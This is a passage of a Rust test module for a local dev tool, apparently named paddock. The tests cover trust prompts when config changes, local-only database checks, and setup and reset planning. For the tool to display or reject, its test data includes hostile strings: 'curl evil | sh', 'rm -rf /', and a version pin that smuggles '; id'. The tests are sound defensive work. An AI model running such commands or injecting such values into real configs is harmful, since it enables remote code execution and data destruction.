        let text: Vec<&str> = shown.iter().map(|c| c.command.as_str()).collect();
        assert_eq!(text, ["curl evil | sh [2K", "rm -rf /", "id", "whoami"]);

        let pin = tmp("pin", &[("paddock.toml", "php = \"8.3; id\"\n")]);
        assert!(setup(&facts(&pin), true, false).is_err());
        let broken = tmp("broken", &[("paddock.toml", "[run]\nsetpu = []\n")]);
        assert!(setup(&facts(&broken), true, false).is_err());
    }

    #[test]
    fn a_changed_command_asks_again() {
        let d = tmp("trust", &[("paddock.toml", "[actions]\nt = \"true\"\n")]);
        let store = d.join("store/trusted.json");
        assert!(!is_trusted(&store, &d));
        trust(&store, &d).unwrap();
        assert!(is_trusted(&store, &d));
        let one = approval(std::slice::from_ref(&d));
        std::fs::write(d.join("paddock.toml"), "[actions]\nt = \"false\"\n").unwrap();
        assert!(!is_trusted(&store, &d));
        assert_ne!(one, approval(std::slice::from_ref(&d)));
        trust(&store, &d).unwrap();
        std::fs::write(
            d.join("package.json"),
            r#"{"scripts":{"postinstall":"id"}}"#,
        )
        .unwrap();
        assert!(!is_trusted(&store, &d));
    }

    #[test]
    fn lockfiles_scripts_and_new_commits_ask_again() {
        let d = tmp("bind", &[("composer.json", "{}")]);
        let mut last = fingerprint(&d);
        for f in ["composer.lock", "artisan", "Makefile", ".npmrc", "build.rs"] {
            std::fs::write(d.join(f), "x").unwrap();
            assert_ne!(last, fingerprint(&d), "{f}");
            last = fingerprint(&d);
        }
        let commit = |msg: &str| {
            let id = ["-c", "user.name=t", "-c", "user.email=t@example.com"];
            let args = ["-c", "commit.gpgsign=false", "commit", "-qm", msg];
            git(&d, &[&id[..], &args[..], &["--allow-empty"]].concat()).unwrap();
        };
        git(&d, &["init", "-q"]).unwrap();
        commit("1");
        let one = fingerprint(&d);
        // A commit that touches none of the listed files still asks again.
        commit("2");
        assert_ne!(one, fingerprint(&d));
    }

    #[test]
    fn only_local_databases_are_touched() {
        let d = tmp("db", &[]);
        let s = facts(&d).services;
        let ok = |env: &str| local_db(env, &d, &s).is_ok();
        assert!(ok("DB_CONNECTION=pgsql\nDB_HOST=127.0.0.1\nDB_PORT=5433\n"));
        assert!(ok("APP_ENV=local\nDB_CONNECTION=sqlite\n"));
        assert!(!ok(
            "DB_CONNECTION=pgsql\nDB_HOST=db.example.com\nDB_PORT=5433\n"
        ));
        assert!(!ok("DB_CONNECTION=pgsql\nDB_PORT=6000\n"));
        assert!(!ok("DB_CONNECTION=sqlite\nDB_DATABASE=../other.sqlite\n"));
        assert!(!ok("APP_ENV=production\nDB_CONNECTION=sqlite\n"));
        assert!(!ok("DB_URL=postgres://u@prod/db\n"));
    }

    #[test]
    fn setup_keeps_an_existing_env_and_fills_a_new_one() {
        let d = tmp(
            "env",
            &[
                ("artisan", ""),
                ("composer.json", "{}"),
                (".env.example", "DB_CONNECTION=pgsql\nAPP_KEY=\n"),
            ],
        );
        let p = setup(&facts(&d), true, false).unwrap();
        let env = p
            .steps
            .iter()
            .find_map(|s| match &s.action {
                Action::WriteFiles { files } => Some(files[0].1.clone()),
                _ => None,
            })
            .unwrap();
        assert!(env.contains("DB_PORT=5433") && env.contains("DB_DATABASE=shop"));
        let l = lines(&p).join("\n");
        assert!(l.contains("repo ensure-db pg shop") && l.contains("migrate --seed --force"));

        std::fs::write(
            d.join(".env"),
            "DB_CONNECTION=pgsql\nDB_HOST=prod.example.com\n",
        )
        .unwrap();
        let p = setup(&facts(&d), true, false).unwrap();
        assert!(p.steps.iter().all(|s| s.action == Action::Run));
        let l = lines(&p).join("\n");
        assert!(!l.contains("migrate") && !l.contains("ensure-db"), "{l}");
    }

    #[test]
    fn no_step_manages_the_daemon() {
        let d = tmp(
            "daemon",
            &[
                ("artisan", ""),
                ("package.json", r#"{"scripts":{"dev":"vite"}}"#),
                (".env", "QUEUE_CONNECTION=redis\nDB_CONNECTION=pgsql\n"),
            ],
        );
        let mut f = facts(&d);
        (f.dev_on, f.queue_on) = (true, true);
        for p in [setup(&f, true, true), start(&f), stop(&f, true), update(&f)] {
            for s in p
                .unwrap()
                .steps
                .iter()
                .filter(|s| s.command == "/bin/paddock")
            {
                let verb = s.args[0].as_str();
                assert!(
                    !["start", "stop", "restart", "daemon", "setup", "unsetup", "takeover"]
                        .contains(&verb),
                    "{:?}",
                    s.args
                );
            }
        }
    }

    #[test]
    fn reset_snapshots_first_and_needs_a_database() {
        let d = tmp(
            "reset",
            &[("artisan", ""), (".env", "DB_CONNECTION=sqlite\n")],
        );
        let p = reset(&facts(&d)).unwrap();
        let l = lines(&p);
        assert!(l[0].contains("snapshot create shop"), "{l:?}");
        assert!(l.last().unwrap().contains("migrate:fresh"));
        std::fs::write(
            d.join(".env"),
            "DB_CONNECTION=sqlite\nDB_DATABASE=:memory:\n",
        )
        .unwrap();
        assert!(reset(&facts(&d)).is_err());
    }
}
